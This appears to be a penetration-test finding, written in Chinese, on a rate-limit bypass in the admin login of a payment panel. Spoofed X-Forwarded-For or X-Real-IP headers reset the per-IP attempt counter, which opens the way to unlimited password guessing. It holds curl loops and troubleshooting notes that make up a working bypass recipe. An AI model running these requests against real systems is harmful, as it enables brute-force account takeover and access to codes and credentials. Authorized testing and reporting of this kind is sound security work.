# GptCenter Pay :8090 管理登录限速：桶键为客户端可控 IP 头，可无限重置

## 一句话
`POST /api/v1/auth/login` 的唯一防暴破护栏是「同一桶 5 次真校验 → 第 6 发 code=10007」的应用层计数；
桶键取**客户端完全可控**的 `X-Forwarded-For` / `X-Real-IP`（Gin `ClientIP` 一类多来源解析），
且**不按用户名分桶**。同一时间窗内换一个 IP 头值即得全新 5 次配额 ⇒ 可对 admin 做无上限在线口令猜解。

## 前置条件
- 目标管理面可达：`http://<TARGET_IP>:8090`，JSON 接口 `POST /api/v1/auth/login`
- 零账号 / 零 Cookie / 零 Authorization；只需能自定义请求头
- **必须 `curl --noproxy '*'` 直连**：走 mitm/企业代理会改写源 IP 与头，本判定直接失真（最常见的假阴性来源）
- 串行 1.6~1.7s 即可；单桶阈值仅 5，不要并发，否则会自己打乱「同一窗口」的判读

## 判读总纲：所有响应都是 HTTP 200，只能看 body 的 code
| code | body 长度 | 含义 |
|---|---|---|
| `10002` | 51B | 用户名或密码错误 → **正常真校验，计入桶** |
| `10007` | 69B | 登录失败次数过多，请稍后再试 → **该桶已锁** |
| `10003` | — | 管理员已存在，无法初始化（`/api/v1/auth/init`） |

响应**无 429、无 Retry-After、无 X-RateLimit-\***，用状态码判限速会全判错。

## 0) 在场基线（两发）
```bash
H=http://<TARGET_IP>:8090; J='Content-Type: application/json'

curl -sS --noproxy '*' -X POST "$H/api/v1/auth/login" -H "$J" \
  --data '{"username":"admin","password":"zz_wrong_9f3a"}' \
  -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 51B / {"code":10002,"message":"用户名或密码错误"}   ← 限速窗口已复位

curl -sS --noproxy '*' "$H/api/v1/auth/me" -w ' [%{size_download}B]\n'
# 期望 200 / 45B / {"code":10002,"message":"缺少认证令牌"}       ← 管理面 Bearer 门在位
```

## 1) 打满桶：确认阈值 = 5 次真校验/桶
```bash
for i in $(seq 1 6); do
  curl -sS --noproxy '*' -X POST "$H/api/v1/auth/login" -H "$J" \
    --data '{"username":"admin","password":"zz_wrong_9f3a"}' \
    -w " [%{http_code} %{size_download}B]\n"
  sleep 1.7
done
# shot#1..5 → 200 / 51B / code=10002
# shot#6    → 200 / 69B / code=10007
```

## 2) 键判定矩阵（核心，四发必须在同一时间窗内，间隔 ~1.7s）
```bash
# (a) T+1.7s 换 XFF
curl -sS --noproxy '*' -X POST "$H/api/v1/auth/login" -H "$J" \
  -H 'X-Forwarded-For: 198.51.100.11' \
  --data '{"username":"admin","password":"zz_wrong_9f3a"}'
# → 200 / 51B / code=10002      ← 新桶

# (b) T+3.4s 再换一个 XFF
curl -sS --noproxy '*' -X POST "$H/api/v1/auth/login" -H "$J" \
  -H 'X-Forwarded-For: 198.51.100.22' \
  --data '{"username":"admin","password":"zz_wrong_9f3a"}'
# → 200 / 51B / code=10002      ← 又一个新桶

# (c) T+5.1s 只带 X-Real-IP（不带 XFF）
curl -sS --noproxy '*' -X POST "$H/api/v1/auth/login" -H "$J" \
  -H 'X-Real-IP: 198.51.100.33' \
  --data '{"username":"admin","password":"zz_wrong_9f3a"}'
# → 200 / 51B / code=10002      ← X-Real-IP 同样能重置

# (d) T+6.8s 阴性对照：不带任何 IP 头 + 换用户名 root
curl -sS --noproxy '*' -X POST "$H/api/v1/auth/login" -H "$J" \
  --data '{"username":"root","password":"zz_wrong_9f3a"}'
# → 200 / 69B / code=10007      ← 默认桶仍锁；换用户名无效
```
`(c)` 与 `(d)` 仅相隔 1.7s、只差一个 IP 头，结果却 10002 vs 10007 完全相反 —— 这一对就是全案的核心判据。

## 3) 独立复证：N 发 × N 个不同 XFF，零次 10007
```bash
i=0
for x in $(seq 101 118); do
  i=$((i+1))
  curl -sS --noproxy '*' -X POST "$H/api/v1/auth/login" -H "$J" \
    -H "X-Forwarded-For: 203.0.113.$x" \
    --data '{"username":"admin","password":"zz_wrong_9f3a"}' \
    -w " [$i %{size_download}B]\n"
  sleep 1.6
done
# 18/18 全部 200 / 51B / code=10002：无 10007、无 429、无 code=0
```
只要每发换一个新 XFF 值，5 次/桶的上限就被无限重置。

## 判据（四条缺一不可）
1. **同一窗口内**带新 `X-Forwarded-For` / 新 `X-Real-IP` → `10002`，不带 → `10007` ⇒ 桶键是 IP，且取值来自客户端可控头。
2. 只换 `username`、不带 IP 头 → 仍 `10007` ⇒ **不是按账号锁定**。
3. 两次相反结果间隔仅 ~1.7s ⇒ 排除「限速窗口自然过期」这一解释。
4. N 发 N 个不同 XFF 全程零 `10007`/零 `429` ⇒ 配额可无限续，非单次侥幸。

## 失败 / 常见假阴性
| 现象 | 原因 |
|---|---|
| 全发都是 10002，怎么打都不锁 | 目标没开限速、或阈值更大；先按第 1 步确认真能打到 10007，否则本洞不成立 |
| 换 XFF 仍 10007 | 该实现按 **真实源 IP**（`RemoteAddr`）分桶或前置反代已剥离/覆写转发头；本打法不适用 |
| 换用户名能回到 10002 | 该实现按用户名分桶（见 kb#731 的反例形态），XFF 路线必然无效，别浪费预算 |
| 返回 SPA HTML / 404 | 打到了前端 vhost 或错端口，没落到同源 API |
| 连接重置 / TLS EOF / 全阴性 | 走了平台 mitm 代理 —— 必须 `--noproxy '*'` |
| 偶尔夹一个 10007 | 两发落在不同窗口、或并发导致计数交叉；严格串行 1.6~1.7s |

## 影响与边界
- 限速形同不存在 → 对 `admin` 做**无限次**在线口令猜解；该口无验证码、无账号锁定、无 TOTP 第二因子。
- 一旦命中即得 `Bearer`，可直接读 `/api/v1/cdkeys`（全站兑换码池）、`/api/v1/accounts`、
  `/api/v1/accounts/otp-sessions`（账号与 OTP 凭据）、`/api/v1/settings`（含 DSN），
  以及 `dashboard/overview`、`merchants`、`proxy-configs` 等管理面。
- 定级 medium 的理由：缺陷本体（唯一护栏可被单个请求头绕过）已用四发互斥矩阵 + 18 发独立复证坐实，
  但本轮未命中任何口令、未取得 Bearer 或业务数据，故未升 high。
- **授权边界**：只做「证明可打」与自造口令探测；不做大规模字典喷洒，不生成/删除 CDK，不写任何业务数据。

## 证伪条件
- 若在默认桶已 `10007` 的**同一时间窗**内，换 `X-Forwarded-For` 或换 `X-Real-IP` 后仍返回 `10007`
  → 「按客户端可控 IP 分桶」不成立。
- 若换用户名（如 root）能回到 `10002` → 「不按用户名分桶」不成立。

## 关联
- 同主机同产品的另一条独立缺陷：`/pay/v1/web/*` 商户兑换族漏挂鉴权（kb#27862，
  免凭据 cdkey-check oracle + 号池存量泄露）——两条互相独立，别混为一条。
- 同类打法的其他实例族（判据形态各不同，先判桶键再谈绕过）：
  `XFF 自选分桶键` kb#606（New API/one-api 系）· `按用户名分桶 → XFF 必然无效` kb#731 ·
  `Next.js 源站直连采信 XFF` kb#27548。